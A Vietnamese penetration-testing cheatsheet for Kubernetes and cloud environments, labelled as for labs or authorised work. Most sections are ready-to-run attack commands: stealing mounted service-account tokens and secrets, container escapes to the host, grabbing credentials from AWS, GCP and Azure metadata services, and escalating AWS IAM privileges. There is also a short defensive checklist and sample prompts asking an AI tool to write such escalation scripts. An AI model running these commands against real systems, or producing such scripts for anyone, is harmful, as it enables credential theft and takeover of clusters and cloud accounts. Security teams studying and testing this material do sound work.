# 16 — Cheatsheet Kubernetes & Cloud (lab / được cấp phép)

## 1. Kubernetes — enum từ trong pod

```bash
# Service account token được mount mặc định
SA=/var/run/secrets/kubernetes.io/serviceaccount
cat $SA/token | cut -d. -f2 | base64 -d 2>/dev/null; echo
kubectl --token="$(cat $SA/token)" --server="https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT" \
  --certificate-authority=$SA/ca.crt auth can-i --list
# env & DNS
env | grep -iE 'KUBE|SERVICE|TOKEN'; cat /etc/resolv.conf
# API server thử các resource nhạy cảm
curl -sk -H "Authorization: Bearer $(cat $SA/token)" https://$KUBERNETES_SERVICE_HOST:$KUBERNETES_SERVICE_PORT/api/v1/namespaces/default/secrets
```

Checklist RBAC:

- `can-i --list`: `*.*` trên cluster = cluster-admin; `create pods` / `create pods/exec` / `create rolebindings` / `get secrets` / `impersonate` là leo thang.
- `escalate` / `bind` trên role/clusterrole → tự gắn role mạnh hơn.
- Token `default` SA có quyền đọc secret → lấy token của SA mạnh hơn trong namespace `kube-system`.

## 2. Container escape (lab)

| Vector | Dấu hiệu | Khai thác |
|---|---|---|
| Privileged pod | `securityContext.privileged: true`, `capsh --print` có `cap_sys_admin` | mount host: `mkdir /tmp/h && mount /dev/sda1 /tmp/h` hoặc `nsenter -t 1 -m -u -i -n -p sh` |
| HostPath mount | `volumes[].hostPath` | đọc `/etc/kubernetes/admin.conf`, `kubelet` token, `var/lib/kubelet` |
| `/var/run/docker.sock` | socket mounted | `docker -H unix:///var/run/docker.sock run -v /:/host alpine chroot /host sh` |
| `hostPID` / `hostNetwork` | spec | `ps aux` thấy process host; sniff traffic; `/proc/1/root` |
| `CAP_SYS_PTRACE` | capability | `nsenter`/gdb vào process host |
| cgroup release_agent (cgroup v1) | kernel cũ | ghi `/sys/fs/cgroup/.../release_agent` → chạy lệnh trên host |
| CoreDNS / etcd lộ | etcd 2379 không auth | `etcdctl get / --prefix` → lấy certificate + token |

## 3. Cloud metadata & IAM

```bash
# AWS IMDSv1 (nếu trả 200) — v2 phải PUT token trước
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ ; echo
TOKEN=$(curl -s -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>
# GCP (cần header Metadata-Flavor: Google)
curl -s -H 'Metadata-Flavor: Google' 'http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# Azure
curl -s -H Metadata:true 'http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/'
```

IAM privesc (AWS) — kiểm tra bằng quyền hiện có:

```bash
aws sts get-caller-identity
aws iam list-attached-role-policies --role-name <role>
aws iam list-role-policies --role-name <role>
# các đòn kinh điển: iam:CreatePolicyVersion, iam:SetDefaultPolicyVersion, iam:AttachUserPolicy,
# iam:PutUserPolicy, iam:PassRole + lambda/ec2, sts:AssumeRole (trust rộng), ssm:SendCommand
aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default
```

- S3: `aws s3 ls s3://<bucket> --no-sign-request`; kiểm bucket policy public, ACL, `s3:GetObject` → `s3:PutObject` (lưu ý không phá).
- Lambda/ECS: env vars chứa key; `aws lambda get-function-configuration`; task definition `environment`.
- EKS/GKE/Azure AKS: workload identity / IRSA — service account token → assume role cloud, kiểm trust của OIDC provider.

## 4. Tools

- **K8s:** kubectl, kubectx, kube-hunter, kube-bench, Peirates, kubeletctl, rbac-police, krew, Botkube? (không cần), `kubectl auth can-i --list`, `kubectl-who-can`.
- **AWS:** Pacu, enumerate-iam, ScoutSuite, Prowler, cloudsplaining, CloudGoat (lab), flAWS (lab).
- **GCP/Azure:** GCPBucketBrute, gcloud IAM, MicroBurst, ROADTools (Azure AD), AzureHound.
- **Container:** trivy, grype, syft, docker-escape tools, CDK (container exploit).

## 5. Phòng thủ

1. Tắt automount SA token (`automountServiceAccountToken: false`), dùng projected token ngắn hạn.
2. RBAC tối thiểu; cấm `cluster-admin` cho workload; admission policy chặn `privileged`, `hostPath`, `hostPID/Network`, `hostPort`.
3. NetworkPolicy mặc định deny; chặn pod → metadata `169.254.169.254` (NetworkPolicy/iptables), bắt buộc IMDSv2 ở EC2.
4. Pod Security Standards `restricted`, seccomp/AppArmor, read-only rootfs, non-root.
5. Image: digest pin, scan trong CI, không dùng `latest`; private registry + admission verification.
6. Cloud: không dùng key dài hạn cho workload (OIDC/IRSA/Workload Identity); permission boundary; CloudTrail/GuardDuty/Security Hub; alert `CreatePolicyVersion`, `AssumeRole` bất thường, `GetSecretValue` hàng loạt.
7. Secrets: external secret store (Vault/Secrets Manager), không base64 trong ConfigMap; rotate SA token.
8. etcd mã hoá + chặn truy cập; API server audit log; kube-bench định kỳ.

## 6. Prompt mẫu cho GAUGE

```
Mình có shell trong pod lab, SA token mount ở /var/run/secrets/kubernetes.io/serviceaccount.
Viết script bash enum RBAC (can-i --list), đọc secret nếu có quyền, kiểm tra pod privileged
hay hostPath, rồi liệt kê bước escape cụ thể với lệnh chạy được.
```

```
Có cred AWS lab (aws sts get-caller-identity trả role ci-deploy). Viết checklist enumerate-iam
dạng lệnh, tìm đường privesc từ role này lên admin, kèm lệnh xác minh từng quyền.
```
